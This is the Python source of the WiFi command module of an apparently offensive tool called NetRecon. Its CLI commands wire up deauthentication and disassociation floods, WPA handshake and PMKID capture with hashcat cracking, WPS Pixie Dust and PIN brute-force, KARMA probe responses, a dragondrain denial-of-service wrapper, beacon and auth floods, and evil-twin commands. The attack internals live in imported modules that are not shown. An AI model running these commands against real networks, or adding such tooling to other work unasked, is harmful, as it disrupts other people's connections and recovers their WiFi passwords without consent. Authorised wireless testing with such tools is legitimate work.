"""
NetRecon — WiFi Commands
WiFi attacks: monitor mode, deauth, handshake capture, channel control, client enumeration.
"""

import time
import typer
from typing import Optional
from typing_extensions import Annotated
from rich.live import Live
from rich.table import Table
from netrecon.utils.console import console, print_section, print_info, print_error, print_warning, print_success, make_table
from netrecon.utils.root_check import require_root

app = typer.Typer(
    name="wifi",
    help="📡 WiFi operations — monitor mode, deauth, handshake capture",
    no_args_is_help=True,
)

wps_app = typer.Typer(name="wps", help="WPS scan and attack helpers", no_args_is_help=True)
app.add_typer(wps_app, name="wps")


@app.command()
def monitor(
    interface: Annotated[str, typer.Option("-i", "--interface", help="Wireless interface")] = "wlan0",
    off: Annotated[bool, typer.Option("--off", help="Disable monitor mode instead of enabling")] = False,
):
    """Enable or disable monitor mode on a wireless interface."""
    require_root()

    from netrecon.core.wifi_manager import enable_monitor, disable_monitor

    if off:
        print_section("Disable Monitor Mode")
        disable_monitor(interface)
    else:
        print_section("Enable Monitor Mode")
        mon_iface = enable_monitor(interface)
        if mon_iface:
            print_info(f"Use '{mon_iface}' for WiFi commands now.")


@app.command()
def deauth(
    ap: Annotated[str, typer.Option("-a", "--ap", help="Access Point BSSID (MAC address)")],
    target: Annotated[str, typer.Option("-t", "--target", help="Target client MAC (broadcast if omitted)")] = "ff:ff:ff:ff:ff:ff",
    count: Annotated[int, typer.Option("-c", "--count", help="Number of deauth frames (0=infinite)")] = 10,
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor mode interface")] = "wlan0mon",
    method: Annotated[str, typer.Option("-m", "--method", help="Method: scapy or aireplay")] = "scapy",
    interval: Annotated[float, typer.Option("--interval", help="Delay between frames (seconds)")] = 0.1,
):
    """Send deauthentication frames to disconnect a client from an AP."""
    require_root()
    print_section("Deauthentication Attack")

    from netrecon.utils.validators import validate_mac

    if not validate_mac(ap):
        print_error(f"Invalid AP MAC: {ap}")
        raise typer.Exit(1)

    if target != "ff:ff:ff:ff:ff:ff" and not validate_mac(target):
        print_error(f"Invalid target MAC: {target}")
        raise typer.Exit(1)

    if method == "aireplay":
        from netrecon.core.deauth import send_deauth_aireplay
        send_deauth_aireplay(interface, ap, target if target != "ff:ff:ff:ff:ff:ff" else None, count)
    else:
        from netrecon.core.deauth import send_deauth
        send_deauth(interface, ap, target, count, interval)


@app.command()
def capture(
    ap: Annotated[str, typer.Option("-a", "--ap", help="Target AP BSSID")],
    channel: Annotated[int, typer.Option("-c", "--channel", help="AP channel")],
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor mode interface")] = "wlan0mon",
    output: Annotated[Optional[str], typer.Option("-o", "--output", help="Output file path (without extension)")] = None,
    timeout: Annotated[int, typer.Option("-t", "--timeout", help="Capture timeout in seconds")] = 60,
    no_deauth: Annotated[bool, typer.Option("--no-deauth", help="Don't send deauth to trigger handshake")] = False,
):
    """Capture a WPA handshake from a target access point."""
    require_root()
    print_section("WPA Handshake Capture")

    from netrecon.utils.validators import validate_mac
    from netrecon.core.handshake import capture_handshake

    if not validate_mac(ap):
        print_error(f"Invalid AP MAC: {ap}")
        raise typer.Exit(1)

    capture_handshake(
        interface=interface,
        ap_bssid=ap,
        channel=channel,
        output_file=output,
        timeout=timeout,
        deauth=not no_deauth,
    )


@app.command()
def channel(
    ch: Annotated[int, typer.Argument(help="Channel number to set")],
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor mode interface")] = "wlan0mon",
):
    """Set the wireless interface to a specific channel."""
    require_root()

    from netrecon.utils.validators import validate_channel
    from netrecon.core.wifi_manager import set_channel

    if not validate_channel(ch):
        print_error(f"Invalid WiFi channel: {ch}")
        raise typer.Exit(1)

    set_channel(interface, ch)


@app.command()
def clients(
    ap: Annotated[str, typer.Option("-a", "--ap", help="Target AP BSSID")],
    ch: Annotated[int, typer.Option("-c", "--channel", help="AP channel")],
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor mode interface")] = "wlan0mon",
    duration: Annotated[int, typer.Option("-d", "--duration", help="Scan duration in seconds")] = 15,
    save: Annotated[bool, typer.Option("--save", help="Save results to file")] = False,
):
    """List clients connected to a specific access point."""
    require_root()
    print_section("Client Enumeration")

    from netrecon.utils.validators import validate_mac
    from netrecon.core.wifi_manager import scan_clients, display_clients

    if not validate_mac(ap):
        print_error(f"Invalid AP MAC: {ap}")
        raise typer.Exit(1)

    results = scan_clients(interface, ap, ch, duration)
    if results:
        display_clients(results)
        if save:
            from netrecon.utils.reporter import save_scan_results
            save_scan_results(results, "client_scan")
    else:
        print_warning("No clients found.")


@app.command("pmkid")
def pmkid(
    bssid: Annotated[str, typer.Option("-b", "--bssid", help="Target AP BSSID")],
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor interface")] = "wlan0mon",
    output_dir: Annotated[str, typer.Option("-o", "--output-dir", help="Output directory")] = "output/pmkid",
    timeout: Annotated[int, typer.Option("-t", "--timeout", help="Capture timeout seconds")] = 60,
    crack_enabled: Annotated[bool, typer.Option("--crack", help="Run hashcat after extraction")] = False,
    wordlist: Annotated[Optional[str], typer.Option("-w", "--wordlist", help="Wordlist for hashcat")] = None,
):
    """Run PMKID capture and hash extraction, optionally cracking with hashcat."""
    require_root()
    from netrecon.modules.pmkid_attacker import PMKIDAttacker
    from netrecon.utils.validators import validate_mac
    if not validate_mac(bssid):
        print_error(f"Invalid BSSID: {bssid}")
        raise typer.Exit(1)
    if crack_enabled and not wordlist:
        print_error("--wordlist is required with --crack")
        raise typer.Exit(1)
    attacker = PMKIDAttacker(interface, bssid, output_dir)
    print_section("PMKID Attack")
    lines: list[str] = []
    def log(line: str) -> None:
        lines.append(line)
        console.print(f"[dim]{line[-160:]}[/dim]")
    try:
        pcap = attacker.capture(timeout=timeout, on_output=log)
        print_success(f"Capture saved: {pcap}")
        hash_file = attacker.extract_hash(pcap)
        print_success(f"Hash file: {hash_file}")
        try:
            console.print(open(hash_file, errors="ignore").read()[:1200] or "[warning]No hashes extracted[/warning]")
        except OSError:
            pass
        if crack_enabled and wordlist:
            password = attacker.crack(hash_file, wordlist, on_output=log)
            if password:
                print_success(f"Password recovered: {password}")
            else:
                print_warning("Hashcat completed without a recovered password.")
    except RuntimeError as exc:
        print_error(str(exc))
        raise typer.Exit(1)


@wps_app.command("scan")
def wps_scan(
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor interface")] = "wlan0mon",
    timeout: Annotated[int, typer.Option("-t", "--timeout", help="wash timeout seconds")] = 30,
    session_dir: Annotated[str, typer.Option("--session-dir", help="Session output directory")] = "output/sessions/wps",
):
    """Find WPS-enabled access points with wash."""
    require_root()
    from netrecon.modules.wps_attacker import WPSAttacker
    attacker = WPSAttacker(interface, session_dir)
    try:
        targets = attacker.scan(timeout)
    except RuntimeError as exc:
        print_error(str(exc)); raise typer.Exit(1)
    table = make_table("WPS Targets", [("BSSID", "key"), ("CH", "accent"), ("RSSI", "value"), ("WPS", "warning"), ("Locked", "value"), ("ESSID", "value")])
    for t in targets:
        table.add_row(t["bssid"], str(t["channel"]), str(t["rssi"]), str(t["wps_version"]), str(t["locked"]), t["essid"])
    console.print(table)
    print_success(f"Saved {len(targets)} target(s) to {session_dir}/wps_targets.json")


@wps_app.command("attack")
def wps_attack(
    bssid: Annotated[str, typer.Option("-b", "--bssid", help="Target BSSID")],
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor interface")] = "wlan0mon",
    pixie: Annotated[bool, typer.Option("--pixie", help="Run Pixie Dust only")] = False,
    smart: Annotated[bool, typer.Option("--smart", help="Pixie first, fallback to PIN brute-force")] = False,
    delay: Annotated[float, typer.Option("--delay", help="Delay between PIN attempts")] = 1.0,
):
    """Run WPS Pixie Dust or PIN brute-force via reaver."""
    require_root()
    from netrecon.modules.wps_attacker import WPSAttacker
    from netrecon.utils.validators import validate_mac
    if not validate_mac(bssid):
        print_error(f"Invalid BSSID: {bssid}"); raise typer.Exit(1)
    attacker = WPSAttacker(interface)
    def log(line: str) -> None:
        console.print(f"[dim]{line[-160:]}[/dim]")
    try:
        result = attacker.pixie_dust(bssid, on_output=log) if pixie else attacker.pin_smart(bssid, delay=delay, on_output=log) if smart else attacker.pin_bruteforce(bssid, delay=delay, on_output=log)
    except RuntimeError as exc:
        print_error(str(exc)); raise typer.Exit(1)
    if result.get("success"):
        print_success(f"WPS result PIN={result.get('pin') or '?'} PSK={result.get('psk') or '?'}")
    else:
        print_warning("No PIN/PSK recovered.")


@app.command("probe")
def probe(
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor interface")] = "wlan0mon",
    duration: Annotated[int, typer.Option("-d", "--duration", help="Capture duration seconds")] = 60,
    karma: Annotated[bool, typer.Option("--karma", help="Also start KARMA beacon responses")] = False,
    session_dir: Annotated[str, typer.Option("--session-dir", help="Session output directory")] = "output/sessions/probes",
):
    """Harvest probe requests and build per-device SSID history."""
    require_root()
    from netrecon.modules.probe_harvester import ProbeHarvester
    harvester = ProbeHarvester(interface, session_dir, karma=karma)
    harvester.start()
    try:
        for i in range(duration):
            time.sleep(1)
            if i % 2 == 0:
                table = make_table("Probe Request Harvester", [("MAC", "key"), ("Vendor", "muted"), ("SSIDs", "value"), ("Signal", "accent")])
                for dev in harvester.history()[:15]:
                    table.add_row(dev["MAC"], dev["vendor"], ", ".join(dev["probed_ssids"][:5]), str(dev["last_signal"]))
                console.print(table)
    except KeyboardInterrupt:
        pass
    finally:
        harvester.stop()
        print_success(f"Saved probe history: {session_dir}/probe_history.json")


@app.command("beacon-audit")
def beacon_audit(
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor interface")] = "wlan0mon",
    duration: Annotated[int, typer.Option("-d", "--duration", help="Audit duration seconds")] = 30,
):
    """Audit beacon security posture and score APs."""
    require_root()
    from netrecon.modules.beacon_auditor import BeaconAuditor
    auditor = BeaconAuditor(interface)
    auditor.start()
    try:
        time.sleep(duration)
    except KeyboardInterrupt:
        pass
    finally:
        auditor.stop()
    table = make_table("Beacon Security Audit", [("Score", "accent"), ("SSID", "key"), ("BSSID", "value"), ("Enc", "warning"), ("PMF", "value"), ("WPS", "value"), ("Findings", "muted")])
    for a in auditor.audits():
        findings = "; ".join(f.message for f in a.findings[:3]) or "No major issues"
        table.add_row(str(a.score), a.ssid, a.bssid, a.encryption, "yes" if a.pmf else "no", a.wps_version or ("yes" if a.wps else "no"), findings)
    console.print(table)


@app.command("uncloak")
def uncloak(
    bssid: Annotated[str, typer.Option("-b", "--bssid", help="Hidden AP BSSID")],
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor interface")] = "wlan0mon",
    timeout: Annotated[int, typer.Option("-t", "--timeout", help="Wait timeout seconds")] = 120,
):
    """Reveal hidden SSID from association/probe-response frames."""
    require_root()
    from netrecon.modules.probe_harvester import HiddenSSIDUncloaker
    uncloaker = HiddenSSIDUncloaker(interface, bssid, lambda e: print_success(f"Hidden AP ({e['bssid']}) -> SSID: {e['ssid']}"))
    uncloaker.start()
    try:
        deadline = time.time() + timeout
        while time.time() < deadline and not uncloaker.result():
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        uncloaker.stop()
    if not uncloaker.result():
        print_warning("SSID not observed before timeout.")


@app.command("dragonblood")
def dragonblood(
    bssid: Annotated[str, typer.Option("-b", "--bssid", help="Target BSSID")],
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor interface")] = "wlan0mon",
    research_only: Annotated[bool, typer.Option("--research-only", help="Required acknowledgement for research tests")] = False,
    drain: Annotated[bool, typer.Option("--dragondrain", help="Run dragondrain wrapper if installed")] = False,
):
    """WPA3 Dragonblood research-mode checks."""
    from netrecon.modules.dragonblood import DragonbloodTester
    try:
        tester = DragonbloodTester(interface, bssid, research_only=research_only)
    except ValueError as exc:
        print_error(str(exc)); raise typer.Exit(1)
    for cve, desc in tester.side_channel_info().items():
        print_info(f"{cve}: {desc}")
    print_warning(tester.downgrade_note().details)
    if drain:
        require_root()
        result = tester.dragondrain_dos(lambda line: console.print(f"[dim]{line}[/dim]"))
        print_info(f"{result.test}: {result.status} - {result.details}")


@app.command("mgmt")
def mgmt(
    bssid: Annotated[str, typer.Option("-b", "--bssid", help="AP BSSID")],
    interface: Annotated[str, typer.Option("-i", "--interface", help="Monitor interface")] = "wlan0mon",
    mode: Annotated[str, typer.Option("--mode", help="disassoc, action, auth-flood, beacon-flood")] = "disassoc",
    target: Annotated[str, typer.Option("-t", "--target", help="Target client MAC")] = "ff:ff:ff:ff:ff:ff",
    count: Annotated[int, typer.Option("-c", "--count", help="Frame count")] = 50,
):
    """Inject selected 802.11 management frames."""
    require_root()
    from netrecon.modules.mgmt_injector import ManagementFrameInjector
    inj = ManagementFrameInjector(interface)
    if mode == "disassoc":
        sent = inj.disassoc_flood(bssid, target, count)
    elif mode == "action":
        sent = inj.action_frame(bssid, target, count=count)
    elif mode == "auth-flood":
        sent = inj.auth_flood(bssid, count)
    elif mode == "beacon-flood":
        proc = inj.beacon_flood_mdk4()
        print_info(f"mdk4 started with PID {proc.pid}. Stop it manually when done.")
        return
    else:
        print_error("Invalid --mode"); raise typer.Exit(1)
    print_success(f"Sent {sent} frame(s).")


# ── Register Evil Twin & KARMA commands ───────────────────────────────────────
from netrecon.commands.evil_twin_cmds import register_evil_twin_commands  # noqa: E402
register_evil_twin_commands(app)
